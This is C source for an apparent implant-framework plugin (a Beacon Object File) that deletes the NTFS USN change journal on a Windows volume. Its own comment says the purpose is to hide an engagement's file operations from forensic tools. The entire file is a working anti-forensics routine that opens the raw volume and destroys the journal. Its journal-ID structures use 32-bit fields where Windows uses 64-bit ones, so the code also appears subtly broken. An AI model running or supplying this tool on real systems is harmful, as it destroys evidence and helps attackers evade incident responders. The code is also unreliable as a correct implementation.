/*
 * bof-usnjrnl-stomp [volume]
 *
 * Delete the NTFS USN change journal on a volume (default C:).  The journal
 * is the source for `fsutil usn readjournal` and many DFIR tools, so removing
 * it hides the file operations performed during the engagement.
 *
 * FSCTL_QUERY_USN_JOURNAL is used to get the current journal ID, then
 * FSCTL_DELETE_USN_JOURNAL removes it.  Requires administrator and access to
 * the raw volume.
 *
 * This is destructive: the journal is gone until Windows recreates it.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

#ifndef FSCTL_QUERY_USN_JOURNAL
#define FSCTL_QUERY_USN_JOURNAL 0x000900F4
#endif
#ifndef FSCTL_DELETE_USN_JOURNAL
#define FSCTL_DELETE_USN_JOURNAL 0x000900A4
#endif
#ifndef USN_DELETE_FLAG_DELETE
#define USN_DELETE_FLAG_DELETE 0x00000001
#endif

typedef struct {
    DWORD UsnJournalID;
    DWORD DeleteFlags;
} BOF_DELETE_USN_JOURNAL_DATA;

typedef struct {
    DWORD UsnJournalID;
    DWORD FirstUsn_low, FirstUsn_high;
    DWORD NextUsn_low, NextUsn_high;
    DWORD LowestValidUsn_low, LowestValidUsn_high;
    DWORD MaxUsn_low, MaxUsn_high;
    DWORD MaximumSize_low, MaximumSize_high;
    DWORD AllocationDelta_low, AllocationDelta_high;
} BOF_USN_JOURNAL_DATA;

void go(char *args, int alen)
{
    datap parser;
    char *vol = "C:";
    int vlen = 0;
    char device[64];
    HANDLE h;
    DWORD got = 0;
    BOF_USN_JOURNAL_DATA q;
    BOF_DELETE_USN_JOURNAL_DATA d;

    BeaconDataParse(&parser, args, alen);
    vol = BeaconDataExtract(&parser, &vlen);
    if (!vol || !vol[0]) vol = "C:";
    if (vol[bof_strlen(vol) - 1] == '\\')
        vol[bof_strlen(vol) - 1] = 0;

    bof_strncpy(device, "\\\\.\\", sizeof(device));
    bof_strncat(device, vol, sizeof(device) - bof_strlen(device) - 1);

    BeaconPrintf(CALLBACK_OUTPUT, "================ USN journal stomp ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] volume: %s\n", device);

    h = KERNEL32$CreateFileA(device, GENERIC_READ | GENERIC_WRITE,
                             FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                             OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        bof_error_win32("CreateFile(volume)", KERNEL32$GetLastError(),
                        "cannot open the raw volume; administrator is required");
        return;
    }

    bof_memzero(&q, sizeof(q));
    if (!KERNEL32$DeviceIoControl(h, FSCTL_QUERY_USN_JOURNAL, NULL, 0,
                                  &q, sizeof(q), &got, NULL)) {
        bof_error_win32("FSCTL_QUERY_USN_JOURNAL", KERNEL32$GetLastError(),
                        "the volume has no active USN journal or access was denied");
        KERNEL32$CloseHandle(h);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[*] journal id: 0x%08lx\n",
                 (unsigned long)q.UsnJournalID);

    bof_memzero(&d, sizeof(d));
    d.UsnJournalID = q.UsnJournalID;
    d.DeleteFlags = USN_DELETE_FLAG_DELETE;
    if (KERNEL32$DeviceIoControl(h, FSCTL_DELETE_USN_JOURNAL, &d, sizeof(d),
                                 NULL, 0, &got, NULL))
        BeaconPrintf(CALLBACK_OUTPUT, "[+] journal deleted\n");
    else
        bof_error_win32("FSCTL_DELETE_USN_JOURNAL", KERNEL32$GetLastError(),
                        "the journal could not be deleted");

    KERNEL32$CloseHandle(h);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] Windows will create a new journal; old records are gone\n");
}
